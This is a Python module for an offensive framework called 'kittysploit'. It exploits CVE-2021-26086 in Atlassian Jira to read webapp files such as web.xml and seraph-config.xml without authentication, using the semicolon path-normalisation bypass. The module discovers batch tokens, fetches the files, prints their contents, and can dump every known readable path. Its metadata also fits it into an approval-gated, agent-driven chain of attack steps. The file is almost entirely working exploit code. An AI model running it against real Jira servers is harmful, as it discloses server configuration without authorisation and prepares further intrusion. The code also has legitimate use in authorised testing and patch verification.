#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2021-26086 — read fixed WEB-INF/META-INF files via Jira /s/<batch>/_/;/ bypass."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.jira import Jira

DEFAULT_FILE = "WEB-INF/web.xml"


class Module(Auxiliary, Jira):
    __info__ = {
        "name": "Jira CVE-2021-26086 limited file read",
        "description": (
            "Reads Jira webapp files allowed by CVE-2021-26086 (web.xml, "
            "seraph-config.xml, decorators.xml, META-INF Maven POM artifacts) "
            "through /s/<batch>/_/;/ semicolon path normalization."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2021-26086"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2021-26086",
            "https://jira.atlassian.com/browse/JRASERVER-72695",
        ],
        "tags": ["jira", "atlassian", "lfi", "unauth", "cve-2021-26086", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/jira_cve_2021_26086_detect"],
            },
        },
    }

    file = OptString(DEFAULT_FILE, "Path relative to Jira webapp root (see module docs)", True)
    batch = OptString(Jira.DEFAULT_STATIC_BATCH, "Static batch segment /s/<batch>/_/", False)
    discover_batch = OptBool(True, "Discover batch token from Jira HTML", False)
    try_all_batches = OptBool(True, "Try every batch token until one succeeds", False)
    dump_all = OptBool(False, "Fetch every known readable path", False, advanced=True)

    def _batch_list(self) -> list[str]:
        return self.jira_static_batch_candidates(
            prefer=str(self.batch or "").strip() or None,
            discover_html=self._to_bool(self.discover_batch),
        )

    def run(self):
        batches = self._batch_list()
        try_all = self._to_bool(self.try_all_batches)

        if self._to_bool(self.dump_all):
            any_ok = False
            for path, _marker in self.CVE_2021_26086_READ_PATHS:
                ok, batch, status, body = self.jira_read_cve_2021_26086_file(
                    path,
                    batches=batches,
                    try_all_batches=try_all,
                )
                sym = "+" if ok else "-"
                print_status(f"[{sym}] {path}: HTTP {status}, {len(body)} bytes (batch={batch})")
                if not ok:
                    continue
                any_ok = True
                preview = "".join(chr(b) if 32 <= b < 127 else "." for b in body[:400])
                print_success(f"CVE-2021-26086 — {path}")
                print_status(preview)
            if any_ok:
                self.set_info(severity="medium", cve="CVE-2021-26086", files_disclosed=True)
            else:
                print_error("No readable path returned (patched, wrong batch, or not Jira)")
            return any_ok

        target = str(self.file or DEFAULT_FILE).strip().lstrip("/") or DEFAULT_FILE
        if self.jira_webapp_file_marker(target) is None:
            known = ", ".join(p for p, _ in self.CVE_2021_26086_READ_PATHS)
            print_error(f"Unknown file {target!r}; allowed: {known}")
            return False

        ok, batch, status, body = self.jira_read_cve_2021_26086_file(
            target,
            batches=batches,
            try_all_batches=try_all,
        )
        if not ok:
            print_error(
                f"Could not read {target} (HTTP {status}); patched, WAF, or wrong batch token"
            )
            return False

        preview = "".join(chr(b) if 32 <= b < 127 else "." for b in body[:800])
        print_success(f"CVE-2021-26086 — read {target} via batch {batch}")
        print_status(preview)
        self.set_info(
            severity="medium",
            cve="CVE-2021-26086",
            file=target,
            batch=batch,
            bytes_read=len(body),
        )
        return True